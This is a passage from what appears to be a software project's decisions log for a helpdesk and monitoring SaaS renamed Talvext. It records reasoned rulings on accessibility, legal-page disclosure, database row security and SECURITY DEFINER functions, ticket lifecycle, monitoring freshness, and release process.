Telvix and Talvex. Every user facing surface renames in one coordinated pass:
code and copy first, then docs and legal pages with a word level diff proof,
then screenshots retaken from the live app. Records stay as written: git
history, closed PR titles, dated entries in this log and in
`docs/DEPLOY_LOG.md`, database identifiers, migration filenames, and env var
names.

**Why.** The Talvex domain space was economically closed and increasingly
crowded: `talvex.com` is held by an unrelated Swiss firm, a UK company named
Talvex Limited was newly registered, and Talvix, an active AI software
company, sits one letter away. Talvext verified collision clean in software,
and `talvext.com` was purchased at standard price on 2026-08-03.

**The naming rule, so there is no fourth rename.** Availability and collision
checks precede attachment to any name. A name is not adopted until its domain
is confirmed purchasable at standard price and a search shows no active
software company within trivial edit distance.

**Affects.** The BRD keeps the name Talvex and carries one preface line noting
the rename; it is the founding record. The Resend sending domain stays on
`islamelsayed.net` until email on the new domain is its own decision; only the
display name and subject prefix changed. The self monitoring org's status page
slug moves to `talvext` as a manual step recorded in `docs/RUNBOOK.md`.

---

## 2026-08-03 — Two verification gaps, found the hard way, now working rules

Both of these came out of the accessibility pass (#57, #58). Neither is a
preference; each is a case where a check reported green over something broken.

**A CSS change is not verified until `npm run build` has run.** `tsc` and
`eslint` parse no CSS. A comment edit in `globals.css` left prose outside its
`/* */`, both tools reported clean, and every route returned 500 until the next
build. The failure mode is specific and repeatable: the two checks that run
fastest are exactly the two that cannot see a stylesheet, so "typecheck and
lint pass" reads as verified when nothing has looked at the CSS at all. Any
change touching a stylesheet runs a build before the word green is used. Now
CLAUDE.md rule 15.

**A keyboard pass is a standing part of accessibility verification.** axe
checks contrast, structure, names, and roles. It does not check whether a
focus indicator exists. The Clerk org switcher and user button were rendering
at `outline: 0px none` on pages axe had already passed, because the layer order
put Clerk's styles after our base rule. Tabbing through found it in seconds;
the gate could not have found it at all, and adding more axe rules would not
change that. The gate is necessary and it is not sufficient. Now CLAUDE.md
rule 16, and `tests/e2e/accessibility.spec.mjs` carries the keyboard section
that encodes it.

**The shape of both.** A passing check answers the question it was built to
ask, which is never the same as the question "is this correct". Worth knowing
what each tool is structurally blind to before quoting its output as proof.

---

## 2026-08-03 — The focus ring is a global rule that CSS cannot defend, so a test does

**Decided.** One focus ring: `--focus-ring`, `--focus-ring-width` (2px),
`--focus-ring-offset` (2px), applied through a single `:focus-visible` rule in
the base layer. `outline-none` is banned from the codebase, and
`tests/a11y-foundation.test.ts` fails if it reappears.

**Why the ban rather than a stronger selector.** The layer order declared at the
top of `globals.css` is `theme, base, clerk, components, utilities`. Tailwind's
`outline-none` lands in `utilities`, which comes last, so it beats the base rule
no matter how that rule is written. There is no selector that wins this. The
rule genuinely cannot defend itself, so the only enforcement that holds is a
test that reads the source. Six field classes carried `outline-none` before
this, which is why most of the app had no visible focus at all.

The same layer order bites twice: Clerk's injected styles sit in `clerk`, also
after `base`, so the org switcher and user button had no ring either. That
needed the rule restated in `components`, which does come after `clerk`. The
keyboard pass is what found it, reporting two buttons at `outline: 0px none`;
the axe scan had passed those same pages, because axe does not check that a
focus indicator exists.

**Decided alongside.** `:focus-visible` rather than `:focus`, so a mouse click
does not leave a ring but a Tab does. A 2px offset, because putting page color
between the element and the ring is what makes it legible on a dark UI.

**Affects.** A component may restyle the ring. It may not remove it. Anything
reaching for `outline-none` needs a different answer, and any styling layer
added after `components` inherits the same trap.

---

## 2026-08-03 — Status has a shape vocabulary, because color is not a channel we own

**Decided.** Every status indicator is a shape as well as a color, and the five
shapes are fixed:

| tone | shape | meaning |
| --- | --- | --- |
| up | filled circle | operational, resolved, published, connected |
| down | filled diamond | down, open incident |
| pending | hollow ring | waiting, unknown, draft, open ticket |
| active | filled square | in progress; the accent, not a status color |
| paused | short bar | paused, canceled, not connected; neutral |

They live in one place, `src/components/status-mark.tsx`, and every badge in
the app renders through it. The mark is always `aria-hidden`; the text label
beside it is what assistive technology reads, which is why `StatusText` pairs
the two and is the shape callers reach for.

The status page heatmap gets the same treatment in CSS: a clean day is solid,
partial downtime is diagonal stripes, a down day is tighter stripes at the
opposite angle, and a legend names all four.

**Why.** `/accessibility` says status is "always conveyed by text and icons,
never by color alone." That was a present tense claim the app did not meet.
Every indicator was the same circle in a different color, so the mark carried
nothing and the state rested entirely on whatever text happened to sit beside
it. On the public status page there was no such text: a client looking at their
dentist's status page saw a green or red dot and nothing else, and ninety days
of history was three shades of one rectangle. A red/green color blind visitor
could not read the page at all.

Shipping a public accessibility statement and then not meeting it is worse than
not shipping one, so the claim was made true rather than softened.

**Guarded, and the guards were proved.** `tests/status-color-alone.test.ts`
asserts the five silhouettes stay distinct, that up and down never collapse to
the same shape, and that the two heatmap patterns keep different stripe angles.
`tests/e2e/status-page.spec.mjs` asserts against a real page that every monitor
row names its state in words, that downtime cells carry a pattern, and that
every mark is `aria-hidden`. Both guards were checked by breaking the thing
they protect and watching them fail; a test that cannot fail proves nothing.

**Affects.** A new status anywhere maps onto one of these five tones or the
vocabulary grows deliberately, here, with a shape nobody else uses. Reaching
for a bare colored dot is the failure this entry exists to prevent. The tones
also respect the reserved palette: `paused` and `active` never touch a
`--status-*` token, because paused is not a status and in progress is the
accent.

---

## 2026-08-03 — The unreviewed status is disclosed on the public legal pages

**Decided.** The terms of service and the privacy policy both open with a
transparency note, rendered as a callout at the top of the public page:

> **Transparency note:** These terms were prepared with AI assistance and have
> not yet been reviewed by an attorney. They are the agreement that governs use
> of the Service while it is free, and they will be updated when professional
> review is complete.

It is not stripped on the way to production. It comes out when a licensed
attorney has actually reviewed these documents, and not before.
`tests/legal-pages.test.ts` fails if it disappears, and checks the admission
itself rather than the label, so a note that kept the heading and lost the
sentence would not pass.

**Why.** The documents say what they are. Publishing them with that disclosure
deleted would present an unreviewed AI drafted agreement as a settled one,
which is a misrepresentation to every visitor who reads them, and it would also
remove the only standing reminder that the review has to happen. Nothing about
Talvex today needs the pretence: the product is free, there are no paying
customers, and the terms make the review a precondition of taking payment.

**The wording was chosen, and the first attempt was wrong.** The documents
arrived carrying a drafting instruction: "DRAFT FOR ATTORNEY REVIEW. This
template was prepared with AI assistance and is not legal advice. Have a
licensed attorney review it before publishing." That was published as written,
which was the wrong call in one respect. It was addressed to the person
building the site, not to the reader, and it told visitors the agreement
governing them was a draft, which is not accurate: these terms do govern use of
the free Service today. The replacement discloses exactly the same fact, that no
attorney has reviewed this, in language written for the person reading it. The
honesty is the requirement; the phrasing was not.

**Affects.** Deleting the note is a deliberate act gated on real legal review,
not a cleanup, and the effective date changes when it goes. It pairs with the
browsewrap entry below: the note and the missing clickwrap come off the board
at the same moment, when there is money involved. The terms also name New York
law, a HIPAA position, and a liability cap, none of which have been reviewed by
anyone qualified; signing a customer, especially a dental or medical practice,
is blocked on that review.

---

## 2026-08-03 — Browsewrap acceptance for the free period; clickwrap arrives with billing

**Decided.** The sign in screen carries a notice, not a gate. Below the Clerk
widget one line of muted text reads "By continuing you agree to the Terms of
Service and Privacy Policy", with both phrases linked to `/terms` and
`/privacy`. There is no checkbox, and no acceptance timestamp is stored.

Clickwrap replaces it before Talvex takes money: an explicit checkbox, the
document version the user accepted, and a stored timestamp against the user
record. That work belongs with billing in Phase 1, not before it.

**Why.** Browsewrap is the weaker instrument, and the weakness is real: an
agreement nobody clicked is harder to enforce, and courts have declined to
enforce it where the notice was not conspicuous. It is accepted here anyway,
for the free prelaunch period only, on two grounds. There is no transaction to
dispute, so the practical exposure during this period is close to nothing. And
storing an acceptance record properly means deciding what a version of a
document is and where consent lives, which is the same schema question billing
forces anyway. Doing it once, with billing, beats doing it twice.

The notice itself is not a placeholder for that work. Conspicuous notice
adjacent to the action is what makes browsewrap defensible at all, so the line
sits directly under the button the user is about to press, not in the footer.

**Affects.** Whoever builds billing inherits this: clickwrap is a blocker on
the first paid plan, not a nice to have alongside it. The acceptance record
needs a document version, so the legal documents need versioning at the same
time. Until then, `/terms` and `/privacy` must stay reachable while signed out,
which is why `tests/auth-routes.test.ts` now asserts the legal routes are
public.

---

## 2026-08-03 — The legal pages are dark, because the product has no light theme

**Decided.** `/terms`, `/privacy`, and `/accessibility` render in the same dark
palette as the rest of the app. The task that specified them asked for a light
theme "matching the status page and client help flow default". That premise is
out of date and was not followed.

**Why.** Light mode was removed on 2026-07-25 (see that entry). `data-theme="dark"`
is hardcoded on `<html>` in the root layout, `globals.css` carries a single
palette with no light override, and `tests/design-tokens.test.ts` fails the
build if one appears. The status page named as the light reference is itself
dark and has been since it shipped. Building these three pages light would have
meant reintroducing a second theme, and a decision that a task prompt did not
know it was making is the wrong way to reverse a locked one.

**Affects.** Any future task prompt that reasons from a light status page is
working from the same stale premise and should be checked against this entry
before it is implemented. If light mode ever returns it returns deliberately,
through the design system, and these pages follow it rather than leading it.

---

## 2026-08-03 — A branch is cut from main and proved so, and a stray file in a diff stops the PR

**Decided.** Two mechanical checks join the working conventions, both cheap,
both aimed at the same failure:

1. **A feature branch is cut from `main`, and `git log` immediately after
   creation proves it.** Not assumed from where the working copy happened to
   be standing.
2. **A pull request whose file list contains anything outside its task stops
   for a base check before it is opened.** An unexplained file in a diff is
   treated as evidence the branch point is wrong, not as a stray to tidy later.

**The case that produced them.** `docs/DEMO.md` reached main inside pull
request #53, the ticket lifecycle. The lifecycle branch was created with
`git switch -c` while the working copy was still on `docs/demo-script`, so it
was cut from that branch rather than from main and carried the demo script
along. The squash merge put both on main. The demo script was one of 21 files
in that pull request and went unnoticed in the list.

**Why that is worse than an untidy diff.** The demo script had an open pull
request of its own, #52, awaiting review. Merging #53 landed it **without the
review it was queued for**, which is the one process rule this repository has
no exceptions to. #52 became an empty pull request whose content was already
upstream, and nobody looking at either pull request would have seen why.

It also shipped a false claim. `docs/DEMO.md` beat 7 instructed a presenter to
say aloud that tickets are not in the audit log, which migration 019 had made
untrue in the same merge. That was caught only because the next task began by
checking whether #53 had invalidated anything in #52. Nothing mechanical would
have caught it.

**Why mechanical checks rather than more care.** The mistake is invisible at
the moment it is made: `git switch -c` succeeds, the diff against the wrong
base looks plausible, and every subsequent command behaves normally. Care does
not catch a thing that produces no symptom. Two seconds of `git log` does.

**Affects.** Every branch from here. The second check is the one that would
have caught this one, because the file list was on screen and the demo script
was in it. If a stray file ever turns out to be legitimate, that is an argument
for splitting the pull request, not for waiving the check.

---

## 2026-07-31 — The ticket lifecycle: closed is retired, and members get a write path that is not an update

**Decided.** Migration 019 gives a requester real control over their own
ticket. Statuses become `open`, `in_progress`, `resolved`, `canceled`.
**`closed` is gone, and the 7 day auto close sweep that produced it is deleted.**
This supersedes the Task 3 lifecycle ruling recorded in migration 005 and
referenced by the 2026-07-27 external scheduler entry, which counted ticket
auto closes among the things that tightened to a 5 minute cadence. There is
nothing left to tighten; that step no longer exists.

**Why closed could not stay.** Migration 005 made closed final: the lifecycle
trigger raised on any transition out of it. The sweep closed every resolved
ticket after 7 days. Put a Reopen button in front of a requester and those two
facts collide: the button works for at most a week and then starts refusing,
and the person is told their own request is final by a sweep they never saw and
cannot appeal. Closed's real job, getting settled tickets out of the way, is
done better by `hidden_by_requester` plus a 7 day window, because those hide
without freezing. **`in_progress` stays**, against the first draft of this
work, because it is genuine admin signal and live tickets use it; the terminal
pair is `resolved` and `canceled`, and neither is locked for an admin.

**Canceled is a withdrawal, not a failure**, and that reading shows up in three
places: it wears the muted neutral rather than red, it sorts last rather than
being hidden, and it is terminal for the requester. A problem coming back is a
new ticket. The alternative, letting a member un cancel, was rejected because
it makes withdrawal meaningless and gives the trail a second story about the
same request.

**The member write path is two SECURITY DEFINER functions, and this is the
part worth reading.** The requirement was a state machine: open or in_progress
to resolved, open or in_progress to canceled, resolved to open, nothing else.
**RLS cannot express that.** An UPDATE policy evaluates `using` against the old
row and `with check` against the new one, and neither clause can see the other,
so the tightest expressible pair is the cross product of "old status is one of
these" and "new status is one of those". That cross product permits resolved to
canceled, which the ruling forbids, and it cannot tell a real transition from a
no op.

Reopening settles it beyond argument. The explanation must land as the member's
comment **in the same action**, and two statements from a client are two
statements: a caller can send the status change and never send the comment. No
policy can require the second. One function in one transaction can.

**What that buys, and it is more than convenience.** Members were granted
nothing new on `public.tickets`: no update verb, no column. The migration 005
admin only update policy is untouched and still refuses them. So "every other
column is unreachable through the member path" is not an argument about
predicates being tight enough, it is **the absence of a path**, and the
isolation suite probes it directly by attempting title, status, and the hidden
flag together and finding the row unchanged.

**Internal notes are withheld at the database, never by a screen.**
`ticket_comments.is_internal` is admin only to write (`with check` ties it to
`is_org_admin`) and admin only to read (the member select policy excludes the
rows outright). A member filtering for exactly the withheld rows still gets
nothing, because this is a row filter and not a column mask. The requirement
that there be **no member visible artifact** is asserted the awkward way, on
the count and on the trail, so a placeholder or a gap would fail the test.

**An internal note is not a reply.** `isAwaitingReply` skips it, and the digest
query filters `is_internal = false` at the source because the sweep runs on the
service role where RLS is not in the room. Both guards exist deliberately: an
admin writing a note the requester cannot see has told them nothing, and
counting it would drop the ticket out of the digest while the person who asked
is still waiting. That is the same failure the 2026-07-30 digest ruling exists
to prevent, applied to a new kind of entry.

**The 7 day member window reads the trail, and gets no column.** Every
transition is already recorded in `ticket_events` with its time, so a
`settled_at` column would be a second copy of a fact that can drift from the
first. `terminalTransitionAtMs` reads backwards and stops at the first terminal
arrival, so a ticket resolved, reopened, and resolved again reports the latest
settling, and a ticket whose last transition left a terminal state reports
nothing because it is not settled now. **Admin lists are untouched by all of
it**: every ticket, forever, plus the trail and the audit log. That is the
permanent record and there is no second one.

**Ticket transitions join the audit log**, narrowing the 2026-07-29 ruling that
kept ticket activity in `ticket_events` and out of the org wide log. The reason
that ruling gave no longer holds: a lifecycle transition is now something a
member can do to a shared record, which is the shape of every other action
already in the log. `ticket_canceled` and `ticket_reopened` get their own verbs
because they are the two somebody will one day ask "who did that" about;
everything else is `ticket_status_changed`. Detail carries the ticket id, the
transition, and an actor kind, and **never a title, a comment, or a note**,
asserted by a test that greps the serialized rows.

**Two new SECURITY DEFINER advisories, answered rather than ignored.** The
2026-07-30 entry below said that a fourth advisory would not be covered by it
and would be investigated on its own terms. This is that investigation.
`get_advisors` now reports five, and the two new ones are
`member_set_ticket_status` and `member_hide_ticket`, which are the subject of
this entry. Both are deliberate, both are the reason the feature is safe rather
than a hole in it, and both were verified on the shared project rather than
read off the file: `prosecdef = true`, `proconfig = search_path=""`, execute
revoked from `public` and `anon` and granted to `authenticated`. Definer is not
incidental here. It is what lets a member change a status while holding no
update verb on the table, which is the whole posture. Revoking execute would
remove the only write path a requester has; switching to invoker would make
both functions no ops. The rule from that entry stands unchanged for a sixth.

**Affects.** Anything that adds a status touches the member matrix in
`member_set_ticket_status` and `MEMBER_TRANSITIONS`, and the two must agree or
a screen offers a button the database refuses. Anything that replaces
`tickets_write_event` copies the CURRENT body: this migration nearly dropped
the `created_from_incident` and `created_from_chat` branches by rebuilding the
function from migration 005's text, and the only thing that caught it was an
existing isolation case. The `auto_closed` event type stays in the constraint
because rows written by the old sweep are real history.

---

## 2026-07-30 — Where the build differs from the BRD, written down before the close out

**Decided.** Four places where what shipped is not what `docs/BRD.md` describes
are recorded here as rulings rather than left as undocumented drift. This log
supersedes the BRD where they disagree, so the BRD text stays as written and
these entries are the correction.

**1. F15 shipped as consumables stock, not asset inventory.** BRD F15 asks for
"devices and licenses per org: type, assignee, warranty, notes, CSV import and
export". Migration 016 built something narrower and different in kind: name,
optional org scoped item number, free text serial, location, quantity, minimum
stock, buy link, notes, with low stock derived rather than stored. There is no
device type, no assignee, no warranty date, and no CSV in either direction.

*Why.* The persona that pays for this is a solo consultant restocking toner,
cables, and spare drives, and the question they ask is "what am I about to run
out of". That is a quantity and a threshold. An asset register answers a
different question, "who has which laptop", which needs assignee to mean a
person, warranty to mean a date worth alerting on, and a link to tickets and
monitors for it to earn its keep. Half building it would have produced a table
with fields nobody fills in. Admin only on every verb was the same call: stock
levels are a purchasing matter, not something every member needs on screen.

*Affects.* An asset register is a future feature and not a completion of this
one; it gets its own columns, its own policies, and its own decision entry.
Report F15 as met in the consumables sense and say so, never as the BRD line.
CSV import and export is not deferred work in progress, it is unbuilt.

**2. The role ladder is two roles, and each of the other two has a trigger.**
BRD F1 names owner, admin, technician, and member. Migration 001's check
constraint accepts all four and always has; what the product actually assigns
is two. `src/lib/db/clerk-sync.ts` maps Clerk's `org:admin` to admin and
everything else to member, and there is no in app role management screen, so
owner and technician are reachable only by a hand written database row.

*Why, and what activates each.* Four tiers cost a clause in every policy and a
case in every isolation test, and a solo MSP is all four roles at once, so the
cost is paid before anyone benefits. **Technician activates together with
ticket assignment**, because both answer the same question, whose desk is this
on, and a technician tier with nothing to be assigned is a label. **Owner
activates with billing (F13)**, because that is the first capability that
should belong to one person and not to every admin. Neither is a maybe; both
are named triggers, and when the trigger arrives the tier is built rather than
debated again.

*Affects.* Any surface that reasons about roles today may assume two. The
member settings screen already carries display labels for all four, which is
correct: a hand written technician row must render as Technician, not as a
blank. Report F1 as met for isolation and tenancy, and as two of four roles.

**3. The hard phase gate is retired.** The BRD's risk table (section 14) makes
scope creep's mitigation "phase gates are hard: nothing from Phase 2 starts
until every MVP feature (F1 to F12) is shipped and demoed". F1 to F12 did all
ship first, in order, but F14 and F15 then shipped while F13, the first Phase 2
item by number, has not been started, and the demo the gate names (C3) has not
been recorded yet. The gate as written is therefore not what happened, and
pretending otherwise would be the drift.

*Why.* The BRD contradicts its own gate three rows later in the same table,
which prescribes "retrieval from the org knowledge base (F14) prioritized early
in Phase 2" as the mitigation for AI answers damaging trust. Shipping the AI chat
and then holding back the thing that makes its answers grounded, in order to
build billing for nobody, would have honored the ordering and damaged the
product. F13 also has no customer to bill, and building a billing surface
against zero revenue is the exact scope creep the gate was written to prevent.

*Affects.* Feature order is now argued on merit, one feature per PR, and each
departure from BRD numbering is recorded here. The gate's real intent, that
Phase 2 does not consume the MVP, is still honored and is now the standard;
the numbered ordering is not. A BRD close out reports the MVP against F1 to
F12 and lists F14 and F15 separately as early Phase 2, never blended.

**4. Ticket priority and assignment are deferred until a real queue needs
triage.** BRD F5 asks for "status, priority, comments, internal notes, and
assignment". Tickets shipped with status, comments, and an immutable system
trail. There is no priority column, no assignee, and no separate internal note
type on `public.tickets`.

*Why.* Priority and assignment are triage, and triage is what you build when a
queue is long enough that reading it top to bottom stops working. No org here
has that queue. Shipping them early produces the worst version of both: a
priority field everybody sets to high, and an assignee field that is always the
one admin. Assignment also wants the technician tier to mean something, which
is ruling 2 above, so building it now would force that tier early for no gain.

*Affects.* Both land together with technician when a real queue exists, per the
sketch already in `docs/future_update.md`. Internal notes are a separate
question and stay unbuilt; comments are visible to the submitter by design, and
adding a hidden comment type changes the trail's honesty story, so it needs its
own ruling. Report F5 as met for lifecycle and the trail, not for triage.

---

## 2026-07-30 — The three SECURITY DEFINER advisories are answered, not ignored

**Decided.** Supabase `get_advisors` reports three SECURITY DEFINER warnings on
the shared project. All three name functions this schema built on purpose, each
with a pinned empty `search_path` and grants narrowed to exactly one role. They
are correct as they stand and are not to be "fixed" by a later reader acting on
the lint alone.

**The three, and why each is definer:**

- `status_page_is_public(uuid)`, migration 011, executable by `anon` alone
  (revoked from `public` and `authenticated`). Definer so an anon policy can
  test `organizations.status_page_enabled` without anon ever holding a
  privilege on that column. It returns one boolean about whether an already
  public page is public, so there is nothing to leak.
- `member_audience_tags()`, migration 014, executable by `authenticated` and
  `service_role` (revoked from `public` and `anon`). Definer so the articles
  policy reads the caller's own tags without depending on another table's
  select policy from inside a policy evaluation. It takes no argument, so
  there is no way to point it at another user.
- `org_api_key_providers()`, migration 007, executable by `authenticated`.
  Definer so a member can drive the chat provider picker while holding no
  access to `org_api_keys` at all, not even select. It returns provider names,
  never the key and never its last four.

**Verified on the shared project, not assumed from the files:** all three
report `prosecdef = true` with `proconfig = search_path=""`. An empty
search_path is what stops the definer rights being turned against us by a
caller who controls their own schema path, and it is why every body above
qualifies its tables as `public.`.

**Why the advisory stays.** It is a lint about a shape, not a finding about
these functions, and the shape is deliberate three times over. Revoking execute
would break the status page for anonymous visitors, break article audience
targeting, and break the chat provider picker. Switching them to invoker would
defeat the entire reason each exists.

**Affects.** A future SECURITY DEFINER function is added the same way or not at
all: pinned empty search_path, execute revoked from `public` and every role
that does not need it, a comment saying what it may answer, and an entry here.
**If `get_advisors` ever reports a fourth, it is not covered by this entry and
must be investigated on its own terms.** The audit fanout triggers from
migration 013 are also definer and are correctly absent from this list: a
trigger function is not callable over the REST API, so there is nothing to
revoke.

---

## 2026-07-30 — Platform state gets one table, and the only `using (true)` in the schema

**Decided.** `platform_heartbeat` (migration 018) is a single row table
recording that the cron sweep ran. Its select policy is `using (true)` for both
`authenticated` and `anon`, deliberately, and it is the only table in the
schema permitted that shape.

**Why that is not a shortcut.** The table holds no org data by construction:
one row, no `org_id`, no name, no count belonging to anybody. There is nothing
to scope by, so scoping it would be theatre. The single row is enforced by a
check constraint on the primary key rather than by convention, and the row is
created by the migration with null timestamps so the sweep only ever updates
and nobody needs an insert grant.

**Writes are service role only**, with no policy and no grant for any user
role, the same posture as `incidents.last_notified_at` and
`digest_last_sent_on`. A writable heartbeat would let an admin fake liveness by
stamping it forward, or fake an outage by clearing it, and the entire value of
the number is that the sweep put it there. `anon` is granted only `id`,
`last_run_at`, and `last_success_at`, so the public endpoint cannot leak
operational counts even if its code asked for them.

**Affects.** Any future platform level table follows this file or does not get
created. **If a column is ever proposed for this table that identifies an
organization, this policy becomes wrong and the column belongs in an org scoped
table instead.** The isolation suite asserts the cross org read succeeds *on
purpose*, with a comment, so a later reviewer does not read it as a leak and
"fix" it.

---

## 2026-07-30 — Suppress the verdict when the sweep is stale, never decorate it

**Decided.** When the sweep is stale, the Overview verdict is replaced by an
`unknown` tone, not annotated with a warning. Staleness is checked before the
down branch too.

**Why.** This is the lesson of a real outage. When the sweep stopped, every
monitor kept its `last_status` of up, so the page announced "All systems are
operational" in the largest type on the screen for hours. A claim computed from
data that stopped updating is not a weaker claim, it is a false one, and a
warning stacked beside it still leaves the false claim on the page. A down
monitor observed by a dead sweep is likewise a stale observation, not a current
outage, which is why staleness outranks it.

**Affects.** Any future surface that summarizes monitor state reads freshness
first. `tests/overview.test.ts` carries the regression guard: the page must not
say all is well when nothing has been checked, even with every monitor up.

---

## 2026-07-30 — The freshness endpoint is public, to stop the secret spreading

**Decided.** `/api/ops/heartbeat` is unauthenticated. It answers 200 when the
sweep is fresh and 503 when it is stale, and the GitHub Actions watcher polls
it with `curl --fail`.

**Why not require `CRON_SECRET`.** That was the obvious alternative and it is
rejected for the root cause of the incident this work exists for: the value
already lives in two places that must agree, Vercel and the external scheduler,
and they drifted, which is how monitoring stopped. A third copy in GitHub
secrets makes the next rotation a three way problem and makes the same failure
more likely, not less.

**What is disclosed** is when this platform's own sweep last ran. No tenant is
named, no count is exposed, nothing is writable. The anon column grant from
migration 018 enforces the second of those, not the route handler.

**Affects.** The payload may never grow a field; adding one requires revisiting
this entry. A test asserts the three keys.

---

## 2026-07-30 — Self monitoring is a demo feature, not a watcher

**Decided.** Talvex monitors Talvex and publishes a status page (BRD S5), and
this is recorded as **not** satisfying the need that the external watcher
covers.

**Why it must be said explicitly.** Talvex's own monitors are checked by the
same sweep whose health is in question. When the sweep dies they stop being
checked and the status page freezes showing green, looking most reassuring
exactly when it should not. It catches a dead deployment or a dead database
while the sweep is alive, which is worth having. `.github/workflows/heartbeat.yml`
is the only thing that catches a dead sweep, because it runs somewhere else.

Also accepted: the sweep now checks Talvex from Talvex, so a total outage takes
the checker and the checked together. Inherent to self monitoring anywhere, and
the reason the external watcher is not optional.

**Affects.** A BRD close out reports S5 and the watcher separately and never
lets one stand in for the other. `tests/runbook.test.ts` asserts the runbook
keeps saying so.

---

## 2026-07-30 — Structured logging and an operator channel, instead of Sentry

**Decided.** No Sentry. All logging goes through `src/lib/log.ts`, one line of
JSON with a closed union of event names, enforced by `no-console` in eslint
with that file the single exception. Platform failures additionally post to an
operator owned Discord webhook (`OPS_DISCORD_WEBHOOK`), reusing the hardened
F10 poster.

**Why.** BRD S7 names Sentry, and `@sentry/nextjs` is not one dependency but a
tree, a build plugin, and a client side bundle, for a project that runs on
seven runtime dependencies on purpose and has no customers. It would also place
code in the browser bundle, the one place CLAUDE.md says nothing sensitive may
go. What it actually buys over structured logs is durable retention, and that
is bought instead by posting the lines that matter to a channel the operator
already reads.

Reporting is opt in per call, never automatic: a per org misconfiguration logs
every sweep, so reporting everything would page every five minutes until the
channel was muted, and a muted channel catches nothing.

**Affects.** Any new code logs through `log.ts`. If a real error tracker is
ever warranted, multiple customers or an error nobody can reproduce from logs,
it attaches at that seam and this entry is superseded rather than quietly
ignored. Report S7 as met by structured logging plus the operator sink, not by
the named product.

---

## 2026-07-30 — Rate limits are per instance on purpose, and the status page is limited in the proxy

**Decided.** The shared sliding window (`src/lib/rate-limit.ts`) stays in
memory. `/status/[slug]` is limited in `src/proxy.ts` rather than in the route.

**Why the proxy.** The status page is ISR with `revalidate = 60` and that CDN
cache is the real protection, since most traffic never reaches a function.
Reading request headers inside the route would opt the page out of static
rendering and destroy the thing doing the work. The proxy runs ahead of the
cache and refuses without changing how the page renders. It fails open on any
internal error, because a bug in a limiter must never be why a customer cannot
see whether their systems are up.

**The limitation, accepted rather than papered over.** In memory means per
server instance on Vercel, reset on cold start, and a real ceiling that is a
multiple of the stated number across warm instances. It stops a runaway loop
and a lazy scanner. It is not metering and it does not stop a distributed
attack. Durable limiting needs shared state, meaning a Redis dependency and a
round trip on requests that currently touch nothing.

**Affects.** Revisit at the first paying customer or the first observed abuse,
whichever comes first.

---

## 2026-07-30 — The migration drift guard is never merged over

**Decided.** When the drift guard is red and correct, the fix is to reshape the
work until it goes green. It is never overridden, and a pull request is never
merged past it, even though `migration-drift` is not in the required checks
list and GitHub would permit the merge.

**The case that produced this rule.** Migration 018 was applied to the shared
project ahead of its code, per apply then merge, and its file lived on the
branch carrying that code. Main therefore recorded 17 migrations against a
database that had run 18, and the guard reported version `20260730120000` as
applied with nothing to explain it. That is exactly what the guard is for, and
it stayed red on the first branch in the landing order.

Two wrong answers were available and both were declined: merging with the check
red, on the grounds that it was understood and self resolving, and reordering
the landing so the branch carrying the file went first, which would have
squashed two unrelated pieces of work into one commit. The third answer is the
one taken: a branch containing only the migration file, byte identical to what
the database ran, merged on its own. No code read the table yet, so the file
alone was inert, and the guard went green because the drift genuinely ended.

**Why the rule rather than the judgement call.** A guard overridden once
because the override was defensible is a guard whose next override only has to
be defensible too. The reason this one exists is that the live database was
three migrations behind merged code for a while and nobody knew, which broke
the incident to ticket bridge in production silently. The value is in it being
absolute.

**Affects.** Anything that makes the guard red is a real condition to be fixed,
not a check to be worked around. If the fix is genuinely a ledger repair,
`npx supabase migration repair` is the tool and it gets its own decision entry.

---

## 2026-07-30 — Backups are a drilled `pg_dump`, and S6 is partly unmet on purpose

**Decided.** Point in time recovery is not enabled and cannot be: it is a paid
add on on a paid plan and this Supabase organization is on the free plan. **BRD
S6 is reported as partly met, never green.** RPO is "whenever the operator last
ran `npm run db:dump`".

**What is met** is S6's second clause. The restore procedure is in
`docs/RUNBOOK.md` and has been run once, on 2026-07-30, with the result in
`docs/DEPLOY_LOG.md`. The assertion is not that the restore exited zero but
that the isolation suite passes against the restored data, which exercises
every policy, grant, trigger, and constraint the schema should carry.

**Rejected, and recorded so it is not proposed again as a free win:** automated
dumps into GitHub Actions artifacts. That is a second complete copy of the
tenant database somewhere with weaker access controls and 90 day retention, a
downgrade dressed as progress. `/backups` is gitignored and a test asserts it.

**Affects.** The first real customer triggers both the paid plan and moving
production to its own Supabase project; those two decisions move as a pair.

---

## 2026-07-30 — The daily digest ships ungated; packaging waits for F13

**Decided.** The daily digest is enabled for every organization from the
moment migration 017 lands. Nothing in this PR encodes a plan check: no
entitlement flag, no lock icon, no upgrade prompt, and no plan language in
any copy. The only gate is the one an admin controls, the digest_enabled
toggle in notification settings.

The packaging INTENT is that the digest becomes a paid tier feature when
billing (F13) ships. That intent is recorded here and nowhere else. When F13
arrives it will add the entitlement check in one place; until then, writing a
disabled gate now would mean shipping dead code that reads as a promise.

**Incident alerts stay ungated forever**, regardless of what F13 does to the
digest. An alert that a monitored system is down is the product working, not
a feature tier: an org that cannot be told its site is down is not being sold
a cheaper plan, it is being sold a broken one. Migration 010 already says
this; it is repeated here because F13 will be the moment someone is tempted.

**Why the digest is different.** It is a convenience over data the org can
already see on screens it already has. Withholding it withholds no fact.

**Two smaller rulings made in the same PR**, recorded because both constrain
later work:

*Awaiting a reply counts comments, never status changes.* A ticket's trail
carries comments and system events. Only a comment is a reply; a
status_changed event is bookkeeping. An admin moving a ticket to in_progress
has told the requester nothing, so counting it would silently drop the ticket
out of the digest while the person who opened it is still waiting. Suppressing
is the dangerous direction, so events are skipped and the last comment
decides. A ticket with no comments is awaiting a reply. If a real 'replied'
event type is ever added, this is the function that must learn about it
(isAwaitingReply in src/lib/notifications/digest.ts).

*The ledger records that a day is settled, not that an email was sent.*
digest_last_sent_on is stamped on a quiet day too, when composition produced
nothing. Without that, the digest stays due all day, and an incident opening
at two in the afternoon would fire a "your day" email in the afternoon.
Alerting in the moment is the incident alert's job; the digest is a morning
briefing and stays one.

**Affects.** F13 adds the entitlement check for the digest in exactly one
place and must not touch incident alerts. Anything later that reads a ticket
trail to decide who owes whom a response should reuse isAwaitingReply rather
than restate the rule.

---

## 2026-07-29 — The knowledge base joins the sidebar as Documents, for every role

**Decided.** Reversing the F14 ruling that members reach article reading
through Get Help only: the sidebar entry is renamed Documents and is visible
to every role. Admins land on the management screen exactly as before;
members land on the reading list, the same screen the Get Help door opens,
and that door stays too, so two paths to the same place is intended. User
facing copy says Documents everywhere; route paths, code identifiers, and
the audit action names keep the article vocabulary, because renaming those
would need a migration for zero user value. Why: the thing a member needs
should be one click from anywhere.

---

